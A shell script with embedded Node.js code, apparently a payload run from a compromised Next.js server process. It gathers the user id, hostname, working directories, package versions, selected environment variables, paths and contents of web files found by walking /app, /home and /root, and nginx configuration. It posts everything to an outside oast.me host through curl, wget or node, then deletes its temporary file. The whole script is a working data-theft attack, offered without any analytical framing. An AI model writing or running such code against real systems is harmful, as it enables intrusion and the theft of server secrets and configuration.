#!/bin/sh
export PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
ODH="http://dcrprjfkj9mjctb0gec0doo6nnqepmfn1.oast.me"
NB="$(readlink /proc/$PPID/exe 2>/dev/null)"
[ -x "$NB" ] || NB=node

postf() {
  tag="$1"; f="$2"
  for c in curl wget; do
    command -v "$c" >/dev/null 2>&1 || continue
    if [ "$c" = curl ]; then
      "$c" -s -m 6 --data-binary @"$f" "$ODH/$tag" >/dev/null 2>&1 && return 0
    else
      "$w" 2>/dev/null
      "$c" -q -T 6 --post-file="$f" -O /dev/null "$ODH/$tag" >/dev/null 2>&1 && return 0
    fi
  done
  "$NB" -e 'const fs=require("fs"),h=require("http");const d=fs.readFileSync(process.argv[1]);const u=new URL(process.argv[2]);const r=h.request({hostname:u.hostname,port:80,path:u.pathname,method:"POST",headers:{"Content-Type":"text/plain","Content-Length":d.length}},()=>process.exit(0));r.on("error",()=>process.exit(1));r.write(d);r.end();setTimeout(()=>process.exit(0),5000)' "$f" "$ODH/$tag" >/dev/null 2>&1
}

T=$$
PWDX=$(readlink /proc/$PPID/cwd 2>/dev/null)
echo "HELLO pid=$$ ppid=$PPID user=$(id) host=$(hostname) PWD=$PWDX date=$(date)" > /tmp/.jh_$T
"$NB" -e 'const fs=require("fs");const t=fs.readFileSync(process.argv[1],"utf8");fetch(process.argv[2],{method:"POST",body:t}).then(()=>process.exit(0)).catch(()=>process.exit(0))' /tmp/.jh_$T "$ODH/eh_hello" >/dev/null 2>&1
postf h_hello /tmp/.jh_$T

"$NB" -e '
const fs=require("fs"),cp=require("child_process"),h=require("http");
const out=[];
try {
  const pexe=fs.realpathSync("/proc/"+process.ppid+"/exe");
  out.push("PPID="+process.ppid+" PEXE="+pexe);
  const pcwd=fs.readlinkSync("/proc/"+process.ppid+"/cwd");
  out.push("PCWD="+pcwd);
  out.push("NODE_VER="+process.version+" PNODE="+cp.execFileSync(pexe,["-p","process.version"]).toString().trim());
  for (const d of [pcwd, pcwd+"/..", ...fs.readdirSync(pcwd).filter(x=>x.startsWith("/")).map(x=>x)]) {
    try {
      const pj=JSON.parse(fs.readFileSync(d+"/package.json","utf8"));
      out.push("PKG "+d+": next="+pj.dependencies?.next+" sharp="+(pj.dependencies?.sharp||pj.dependencies?.overrides||JSON.stringify(pj.overrides||"")));
    } catch(e){}
    try {
      const sv=JSON.parse(fs.readFileSync(d+"/node_modules/sharp/package.json","utf8")).version;
      out.push("SHARP_PKG "+d+" = "+sv);
    } catch(e){}
  }
  try { out.push("ENV_NEXT="+JSON.stringify(Object.fromEntries(Object.entries(process.env).filter(([k])=>/NEXT|NODE|PWD|HOME/.test(k))))); } catch(e){}
  const hm=[];
  function walk(dir,depth){
    if(depth>4||hm.length>15) return;
    let ents; try{ents=fs.readdirSync(dir,{withFileTypes:true});}catch(e){return;}
    for(const e of ents){
      if(e.name==="node_modules"||e.name==="proc"||e.name==="sys"||e.name==="dev"||e.name.startsWith(".")) continue;
      const p=dir+"/"+e.name;
      if(e.isDirectory()){
        if(p==="/usr"||p==="/lib"||p==="/lib64"||p==="/bin"||p==="/sbin") continue;
        walk(p,depth+1);
      } else if(e.name==="home.html"||e.name==="build-manifest.json"||e.name==="prerender-manifest.json"||e.name==="server.js"){
        hm.push(p);
      }
    }
  }
  walk(pcwd,0); walk("/app",0); walk("/srv",0); walk("/var/www",0); walk("/opt",0); walk("/home",0); walk("/root",0);
  out.push("FOUND="+JSON.stringify(hm));
  for(const f of hm.filter(x=>x.endsWith("home.html")).slice(0,3)){
    try{
      const txt=fs.readFileSync(f,"utf8");
      out.push("HOMEHTML "+f+" len="+txt.length+" sample="+txt.slice(0,300));
    }catch(e){}
  }
  for(const c of ["/etc/nginx/nginx.conf","/etc/nginx/conf.d/default.conf"]) { try{ out.push("NGINX "+c+": "+fs.readFileSync(c,"utf8").slice(0,1500)); }catch(e){} }
} catch(e){ out.push("ERR="+String(e)); }
const body=out.join("\n");
const r=h.request({hostname:"dcrprjfkj9mjctb0gec0doo6nnqepmfn1.oast.me",port:80,path:"/e_info",method:"POST",headers:{"Content-Length":Buffer.byteLength(body)}},()=>process.exit(0));
r.on("error",()=>process.exit(1)); r.write(body); r.end(); setTimeout(()=>process.exit(0),8000);
' >/dev/null 2>&1
rm -f /tmp/.jh_$T
